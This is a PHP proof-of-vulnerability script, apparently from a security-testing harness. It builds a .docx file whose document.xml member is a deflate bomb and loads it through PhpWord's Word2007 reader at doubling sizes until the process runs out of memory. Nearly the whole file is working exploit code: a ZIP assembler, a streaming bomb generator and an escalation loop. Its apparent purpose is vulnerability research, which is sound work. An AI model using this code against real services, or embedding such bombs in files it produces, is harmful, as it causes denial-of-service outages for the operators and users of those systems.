<?php
declare(strict_types=1);
/* PoV: phpword / zipbomb_document — a small .docx whose word/document.xml member inflates to n bytes (deflate bomb); getFromName decompresses it whole with no size cap
 * Amplifier: a small .docx whose word/document.xml member inflates to n bytes (deflate bomb); getFromName decompresses it whole with no size cap
 * Expected terminal signal: out-of-memory.
 *   composer install && php instances/01-zipbomb-document/pov/main.php
 */
require __DIR__ . '/../../../vendor/autoload.php';

function store_member(string $name, string $data): array {
    return ['name'=>$name,'comp'=>$data,'csize'=>strlen($data),'usize'=>strlen($data),'crc'=>crc32($data),'method'=>0];
}
function deflate_member_streaming(string $name, int $uncompressed): array {
    $ctx = deflate_init(ZLIB_ENCODING_RAW, ['level'=>9]);
    $crc = hash_init('crc32b'); $comp = ''; $chunkSize = 1 << 16;
    $chunk = str_repeat('A', $chunkSize); $remaining = $uncompressed;
    while ($remaining > 0) {
        $piece = $remaining >= $chunkSize ? $chunk : str_repeat('A', $remaining);
        hash_update($crc, $piece); $comp .= deflate_add($ctx, $piece, ZLIB_NO_FLUSH);
        $remaining -= strlen($piece);
    }
    $comp .= deflate_add($ctx, '', ZLIB_FINISH);
    return ['name'=>$name,'comp'=>$comp,'csize'=>strlen($comp),'usize'=>$uncompressed,'crc'=>hexdec(hash_final($crc)),'method'=>8];
}
function assemble_zip(array $members): string {
    $out=''; $central=''; $offset=0;
    foreach ($members as $m) {
        $name=$m['name'];
        $local = pack('V',0x04034b50).pack('v',20).pack('v',0).pack('v',$m['method']).pack('v',0).pack('v',0x21)
            .pack('V',$m['crc']).pack('V',$m['csize']).pack('V',$m['usize']).pack('v',strlen($name)).pack('v',0).$name;
        $out .= $local.$m['comp'];
        $central .= pack('V',0x02014b50).pack('v',20).pack('v',20).pack('v',0).pack('v',$m['method']).pack('v',0).pack('v',0x21)
            .pack('V',$m['crc']).pack('V',$m['csize']).pack('V',$m['usize']).pack('v',strlen($name)).pack('v',0).pack('v',0)
            .pack('v',0).pack('v',0).pack('V',0).pack('V',$offset).$name;
        $offset += strlen($local)+strlen($m['comp']);
    }
    $eocd = pack('V',0x06054b50).pack('v',0).pack('v',0).pack('v',count($members)).pack('v',count($members))
        .pack('V',strlen($central)).pack('V',$offset).pack('v',0);
    return $out.$central.$eocd;
}
function build_docx_bomb(int $uncompressed): string {
    $rels = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        . '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        . '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" '
        . 'Target="word/document.xml"/></Relationships>';
    $ct = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        . '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        . '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
        . '<Default Extension="xml" ContentType="application/xml"/>'
        . '<Override PartName="/word/document.xml" '
        . 'ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
        . '</Types>';
    return assemble_zip([store_member('_rels/.rels', $rels), store_member('[Content_Types].xml', $ct),
        deflate_member_streaming('word/document.xml', $uncompressed)]);
}
function generate(int $n): string {
    return build_docx_bomb($n);
}

function consume(string $data): void {
    $path = sys_get_temp_dir() . '/pov_docx.docx';
    file_put_contents($path, $data);
    (new \PhpOffice\PhpWord\Reader\Word2007())->load($path);
}

/* --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) --- */
function pov_bounded(\Throwable $e): string {
    $lines = explode("\n", $e->getMessage() . "\n" . $e->getTraceAsString());
    if (count($lines) > 40) { $lines = array_slice($lines, 0, 40); }
    return implode("\n", $lines);
}
function pov_escalate(callable $generate, callable $consume): void {
    // 60s watchdog via pcntl if available; a hard fatal (OOM / stack) aborts uncaught.
    if (function_exists('pcntl_async_signals') && function_exists('pcntl_alarm')) {
        pcntl_async_signals(true);
        pcntl_signal(SIGALRM, function () {
            echo "timeout reached\n";
            flush();
            exit(3);
        });
        pcntl_alarm(60);
    }
    $level = 1;
    while (true) {
        echo "input at level {$level} started\n"; flush();
        $t0 = hrtime(true);
        $data = $generate($level);
        $genUs = intdiv(hrtime(true) - $t0, 1000);
        $t1 = hrtime(true);
        try {
            $consume($data);
            $loadUs = intdiv(hrtime(true) - $t1, 1000);
            $bytes = strlen($data);
            echo "input at level {$level} is {$bytes} bytes, generated in {$genUs}ms and consumed in {$loadUs}ms\n";
        } catch (\Throwable $e) {
            // benign per-level domain error (a guard): report and continue
            echo "--- other exception stacktrace started here --- \n";
            echo "at input level {$level} (consumption)\n";
            echo pov_bounded($e) . "\n";
            echo "--- other exception stacktrace ends here --- \n";
        }
        flush();
        $level *= 2;
    }
}

pov_escalate('generate', 'consume');
